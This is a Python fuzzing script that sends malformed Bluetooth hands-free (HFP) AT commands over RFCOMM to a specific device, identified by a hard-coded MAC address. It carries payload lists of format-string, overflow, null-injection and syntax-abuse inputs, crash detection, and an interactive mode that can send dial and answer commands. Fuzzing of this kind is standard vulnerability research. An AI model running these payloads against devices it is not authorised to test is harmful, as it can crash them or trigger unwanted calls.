#!/usr/bin/env python3
"""
HFP AT Command Fuzzer for MAYTON Pro2
Target: btapp HFP service on RFCOMM Channel 7

Based on HFP 1.7 AT command set + fuzzing extensions
"""

import bluetooth
import time
import sys
import argparse
from datetime import datetime

TARGET_MAC = "14:85:54:03:1F:B7"
HFP_CHANNEL = 7

# Standard HFP AT Commands
HFP_COMMANDS = [
    "AT+BRSF",      # Bluetooth Retrieve Supported Features
    "AT+CIND",      # Indicator status
    "AT+CMER",      # Event Reporting
    "AT+CHLD",      # Call Hold and Multiparty
    "AT+CLIP",      # Calling Line Identification
    "AT+CCWA",      # Call Waiting Notification
    "AT+COPS",      # Query Operator Selection
    "AT+CLCC",      # List Current Calls
    "AT+BVRA",      # Bluetooth Voice Recognition Activation
    "AT+VGS",       # Gain of Speaker
    "AT+VGM",       # Gain of Microphone
    "AT+NREC",      # Noise Reduction and Echo Canceling
    "AT+BTRH",      # Bluetooth Response and Hold
    "AT+BINP",      # Bluetooth INPut
    "AT+BLDN",      # Bluetooth Last Dialed Number
    "ATD",          # Dial
    "AT+CHUP",      # Call Hang Up
    "ATA",          # Answer
    "AT+CMEE",      # Mobile Equipment Error
    "AT+BIA",       # Bluetooth Indicators Activation
    "AT+BCC",       # Bluetooth Codec Connection
    "AT+BCS",       # Bluetooth Codec Selection
    "AT+BAC",       # Bluetooth Available Codecs
    "AT+BIND",      # Bluetooth HF Indicators
    "AT+BIEV",      # Bluetooth HF Indicator Value
]

def generate_fuzz_payloads():
    """Generate comprehensive fuzz payloads for AT commands"""
    payloads = []

    # === FORMAT STRING ATTACKS ===
    fmt_strings = [
        "%s", "%n", "%x", "%p", "%d",
        "%s%s%s%s",
        "%n%n%n%n",
        "%x" * 20,
        "%08x." * 20,
        "%s%n%s%n",
        "%.1000d",
        "%.10000s",
        "%p%p%p%p%p%p%p%p",
        "AAAA%08x.%08x.%08x.%08x.%n",
        "%1$n%2$n%3$n%4$n",
        "%1$s%2$s%3$s%4$s",
    ]

    # === INTEGER OVERFLOW ===
    int_overflows = [
        "0",
        "-1",
        "-2147483648",
        "2147483647",
        "2147483648",
        "4294967295",
        "4294967296",
        "9999999999999999999",
        "0x7FFFFFFF",
        "0xFFFFFFFF",
        "0x100000000",
        str(2**31 - 1),
        str(2**31),
        str(2**32 - 1),
        str(2**32),
        str(2**63 - 1),
        str(2**64 - 1),
    ]

    # === BUFFER OVERFLOW ===
    buffer_sizes = [64, 128, 256, 512, 1024, 2048, 4096, 8192, 16384, 32768]
    buffer_chars = ["A", "\x00", "\xff", "\x41\x41\x41\x41"]

    # === BOUNDARY VALUES ===
    boundaries = [
        "0", "1", "127", "128", "255", "256",
        "32767", "32768", "65535", "65536",
    ]

    # === NULL/SPECIAL INJECTION ===
    null_inject = [
        "\x00",
        "A\x00B",
        "\x00" * 10,
        "123\x00456",
        "\x00\x00\x00\x00",
    ]

    # === ENCODING ATTACKS ===
    encoding = [
        "\xff\xfe",           # BOM
        "\xc0\xaf",           # Overlong /
        "\xef\xbf\xbf",       # Noncharacter
        "\xed\xa0\x80",       # Surrogate
        "A" * 100 + "\xc0",   # Truncated UTF-8
    ]

    # === SYNTAX ABUSE ===
    syntax = [
        "",                   # Empty
        "=",
        "==",
        "===",
        "?",
        "??",
        "=?",
        "?=",
        ",",
        ",,,,",
        ";",
        ";;;",
        "\r",
        "\n",
        "\r\n",
        "\r\r\n\n",
        "(",
        ")",
        "()",
        "((()))",
        '"',
        '""',
        '"test"',
        "'",
        "''",
    ]

    # Build payloads for each command
    for cmd in HFP_COMMANDS:
        # Basic command forms
        payloads.append((cmd, f"{cmd}\r\n", "basic"))
        payloads.append((cmd, f"{cmd}?\r\n", "query"))
        payloads.append((cmd, f"{cmd}=?\r\n", "test"))

        # Format strings
        for fmt in fmt_strings:
            payloads.append((cmd, f"{cmd}={fmt}\r\n", "fmt_string"))

        # Integer overflows
        for val in int_overflows:
            payloads.append((cmd, f"{cmd}={val}\r\n", "int_overflow"))

        # Buffer overflows
        for size in buffer_sizes:
            for char in buffer_chars[:2]:  # Just A and \x00 for speed
                payloads.append((cmd, f"{cmd}={char * size}\r\n", f"buffer_{size}"))

        # Boundaries
        for val in boundaries:
            payloads.append((cmd, f"{cmd}={val}\r\n", "boundary"))

        # Null injection
        for null in null_inject:
            payloads.append((cmd, f"{cmd}={null}\r\n", "null_inject"))

        # Syntax abuse
        for syn in syntax:
            payloads.append((cmd, f"{cmd}{syn}\r\n", "syntax"))

    # === MALFORMED AT COMMANDS ===
    malformed = [
        "AT\r\n",
        "at+brsf=1\r\n",           # Lowercase
        "AT +BRSF=1\r\n",          # Space after AT
        "AT+ BRSF=1\r\n",          # Space after +
        "AT+BRSF =1\r\n",          # Space before =
        "AT+BRSF= 1\r\n",          # Space after =
        " AT+BRSF=1\r\n",          # Leading space
        "AT+BRSF=1 \r\n",          # Trailing space
        "AT+BRSF=1\r",             # Only CR
        "AT+BRSF=1\n",             # Only LF
        "AT+BRSF=1",               # No terminator
        "\r\nAT+BRSF=1\r\n",       # Leading CRLF
        "AT+BRSF=1\r\nAT+CIND?\r\n",  # Multiple commands
        "+++ATH\r\n",              # Escape sequence
        "AT+UNKNOWN=1\r\n",        # Unknown command
        "AT+BRSF=1,2,3,4,5\r\n",   # Multiple params
        "AT+BRSF=1;AT+CIND?\r\n",  # Semicolon chain
        "AT+BRSF=" + "1," * 100 + "\r\n",  # Many params
    ]

    for payload in malformed:
        payloads.append(("MALFORMED", payload, "malformed"))

    # === LONG COMMAND NAMES ===
    payloads.append(("LONG_CMD", f"AT+{'A' * 256}=1\r\n", "long_cmd"))
    payloads.append(("LONG_CMD", f"AT+{'A' * 1024}=1\r\n", "long_cmd"))

    return payloads


def connect_hfp(mac, channel, timeout=10):
    """Connect to HFP service via RFCOMM"""
    sock = bluetooth.BluetoothSocket(bluetooth.RFCOMM)
    sock.settimeout(timeout)
    try:
        sock.connect((mac, channel))
        return sock
    except Exception as e:
        print(f"[!] Connection failed: {e}")
        return None


def send_payload(sock, payload, timeout=2):
    """Send payload and capture response"""
    try:
        if isinstance(payload, str):
            payload = payload.encode('latin-1')
        sock.send(payload)
        sock.settimeout(timeout)
        try:
            response = sock.recv(4096)
            return response
        except bluetooth.btcommon.BluetoothError:
            return b"<timeout>"
    except Exception as e:
        return f"<error: {e}>".encode()


def run_fuzzer(mac, channel, delay=0.5, log_file=None):
    """Main fuzzing loop"""
    payloads = generate_fuzz_payloads()
    total = len(payloads)

    print(f"[*] HFP AT Fuzzer")
    print(f"[*] Target: {mac} Channel: {channel}")
    print(f"[*] Total payloads: {total}")
    print(f"[*] Estimated time: {total * delay / 60:.1f} minutes")
    print()

    log = open(log_file, 'w') if log_file else None

    sock = connect_hfp(mac, channel)
    if not sock:
        print("[!] Initial connection failed")
        return

    crashes = []
    errors = []
    interesting = []

    for i, (cmd, payload, category) in enumerate(payloads):
        # Progress
        if i % 50 == 0:
            print(f"[*] Progress: {i}/{total} ({100*i/total:.1f}%)")

        # Reconnect if needed
        if sock is None:
            print(f"[!] Reconnecting after crash...")
            time.sleep(2)
            sock = connect_hfp(mac, channel)
            if not sock:
                crashes.append((i, cmd, payload, "reconnect_failed"))
                print(f"[!!!] CRASH DETECTED - Cannot reconnect!")
                continue

        # Send payload
        try:
            display_payload = repr(payload[:60]) + "..." if len(payload) > 60 else repr(payload)
            response = send_payload(sock, payload)

            # Log
            entry = f"[{i:04d}] {cmd:12s} | {category:15s} | {display_payload:40s} | {response[:100]}"
            if log:
                log.write(entry + "\n")
                log.flush()

            # Check for interesting responses
            if b"ERROR" in response:
                errors.append((i, cmd, payload, response))
            elif response not in [b"<timeout>", b"OK\r\n", b"\r\nOK\r\n"]:
                interesting.append((i, cmd, payload, response))
                print(f"[+] Interesting: {display_payload} -> {response[:50]}")

        except bluetooth.btcommon.BluetoothError as e:
            print(f"[!] BT Error at {i}: {e}")
            crashes.append((i, cmd, payload, str(e)))
            sock = None

        except Exception as e:
            print(f"[!] Error at {i}: {e}")
            errors.append((i, cmd, payload, str(e)))

        time.sleep(delay)

    # Summary
    print()
    print("=" * 60)
    print(f"[*] FUZZING COMPLETE")
    print(f"[*] Total payloads: {total}")
    print(f"[*] Crashes/disconnects: {len(crashes)}")
    print(f"[*] Errors: {len(errors)}")
    print(f"[*] Interesting responses: {len(interesting)}")

    if crashes:
        print()
        print("[!] CRASHES:")
        for idx, cmd, payload, reason in crashes[:10]:
            print(f"    [{idx}] {cmd}: {reason}")

    if log:
        log.close()
        print(f"[*] Log saved to: {log_file}")

    if sock:
        sock.close()


def interactive_mode(mac, channel):
    """Interactive AT command mode"""
    print(f"[*] Interactive HFP AT mode")
    print(f"[*] Target: {mac} Channel: {channel}")
    print(f"[*] Type AT commands, 'quit' to exit")
    print()

    sock = connect_hfp(mac, channel)
    if not sock:
        return

    while True:
        try:
            cmd = input("AT> ").strip()
            if cmd.lower() == 'quit':
                break
            if not cmd:
                continue

            if not cmd.endswith('\r\n'):
                cmd += '\r\n'

            response = send_payload(sock, cmd)
            print(f"<- {response}")

        except KeyboardInterrupt:
            break
        except Exception as e:
            print(f"[!] Error: {e}")
            sock = connect_hfp(mac, channel)

    sock.close()


def main():
    parser = argparse.ArgumentParser(description='HFP AT Command Fuzzer')
    parser.add_argument('-t', '--target', default=TARGET_MAC, help='Target MAC address')
    parser.add_argument('-c', '--channel', type=int, default=HFP_CHANNEL, help='RFCOMM channel')
    parser.add_argument('-d', '--delay', type=float, default=0.3, help='Delay between payloads')
    parser.add_argument('-l', '--log', default=None, help='Log file path')
    parser.add_argument('-i', '--interactive', action='store_true', help='Interactive mode')
    parser.add_argument('--quick', action='store_true', help='Quick test (subset of payloads)')

    args = parser.parse_args()

    if args.interactive:
        interactive_mode(args.target, args.channel)
    else:
        if not args.log:
            args.log = f"/tmp/hfp_fuzz_{datetime.now().strftime('%Y%m%d_%H%M%S')}.log"
        run_fuzzer(args.target, args.channel, args.delay, args.log)


if __name__ == "__main__":
    main()
